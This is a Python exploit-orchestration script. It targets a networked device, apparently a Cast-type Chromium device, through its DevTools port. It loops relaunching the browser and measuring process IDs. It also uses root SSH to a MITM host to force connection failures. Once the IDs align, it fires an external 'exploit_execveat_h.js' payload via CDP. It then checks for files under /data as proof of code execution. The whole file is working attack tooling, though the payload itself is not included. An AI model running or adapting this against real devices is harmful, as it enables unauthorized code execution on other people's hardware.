#!/usr/bin/env python3
"""Fast alignment loop. Measure P (inner) + G (outer) with minimal perturbation and
fire exploit_execveat_h.js the instant gap==0."""
import subprocess, re, json, time, sys
IP='192.168.9.96'
H='/home/ubuntu/ws/HackoogleMini/work/wip-2026-12-21/'
def run(cmd,t=40):
    try: return subprocess.run(cmd,shell=True,capture_output=True,text=True,timeout=t).stdout
    except subprocess.TimeoutExpired: return ''
def cdp_ok(): return run("curl -s -m 2 http://%s:9222/json"%IP,3).strip().startswith('[')
def procs():
    out=run("timeout 12 node /tmp/getprocessinfo.mjs",13)
    try: return json.loads(out.strip().splitlines()[-1])
    except Exception: return None
def innerP(n=12):
    for _ in range(n):
        out=run('timeout 12 node /tmp/cdp_eval.mjs "$(cat /tmp/exploit_pidtid.js)"',13)
        m=re.search(r'ret=(\d+)',out)
        if m: return int(m.group(1))>>16
        time.sleep(0.25)
    return None
def relaunch():
    run('timeout 30 python3 /tmp/cast_relaunch.py >/dev/null 2>&1',32)
    for _ in range(20):
        time.sleep(0.6)
        if cdp_ok(): return True
    return False
def recover():
    print('  [recover 9222]',flush=True)
    run('''ssh -o BatchMode=yes -o ConnectTimeout=8 root@192.168.9.72 "L=/home/tkiethuynh/mitm/mitm.log; n0=\\$(grep -c FAIL_CONN \\$L); touch /home/tkiethuynh/mitm/fail_conn; for i in \\$(seq 1 20); do sleep 2; n=\\$(grep -c FAIL_CONN \\$L); [ \\$((n-n0)) -ge 4 ] && break; done; sleep 2; rm -f /home/tkiethuynh/mitm/fail_conn" >/dev/null 2>&1''',60)
    return relaunch()
def newrenderer(before_ids):
    s=procs()
    if not s: return None,None
    new=[x['id'] for x in s if x['type']=='renderer' and x['id'] not in before_ids]
    return (max(new) if new else None), s
def proof():
    out=run("timeout 18 node /tmp/list_dir2.mjs 'file:///data/' 1500 noback",19)
    try:
        d=json.loads(out.strip().splitlines()[-1]); return [n for n in d['names'] if '-pid-' in n]
    except Exception: return None
def fire():
    return run('timeout 25 node /tmp/cdp_eval.mjs "$(cat %sexploit_execveat_h.js)"'%H,26).strip()[-160:]
if __name__=='__main__':
    budget=float(sys.argv[1]) if len(sys.argv)>1 else 1800
    end=time.time()+budget
    if not cdp_ok() and not recover(): print('no cdp'); sys.exit(1)
    s0=procs() or []
    ids0={x['id'] for x in s0 if x['type']=='renderer'}
    cyc=0
    while time.time()<end:
        if not cdp_ok():
            if not recover(): print('lost'); sys.exit(1)
            s0=procs() or []
            ids0={x['id'] for x in s0 if x['type']=='renderer'}
            continue
        cyc+=1
        ids0={x['id'] for x in (procs() or ids0 and s0) if x['type']=='renderer'} if False else ids0
        before=procs()
        ids0={x['id'] for x in before if x['type']=='renderer'} if before else ids0
        if not relaunch():
            if not recover(): print('relaunch fail'); sys.exit(1)
            continue
        P=innerP()
        G,_=newrenderer(ids0)
        if P is None or G is None:
            print('c%d measure fail P=%s G=%s'%(cyc,P,G),flush=True); continue
        gap=(P-G)%4096
        print('c%d P=%d G=%d gap=%d'%(cyc,P,G,gap),flush=True)
        if gap==0:
            print('*** ALIGNED -> FIRING ***',flush=True)
            r=fire(); print('fire:',r,flush=True)
            time.sleep(5)
            if not cdp_ok(): recover()
            p=proof()
            print('proof /data/*-pid-*:',p,flush=True)
            json.dump({'P':P,'G':G,'r':r,'proof':p},open('/tmp/hit.json','w'))
            sys.exit(0 if p else 2)
    print('budget done, cycles',cyc)
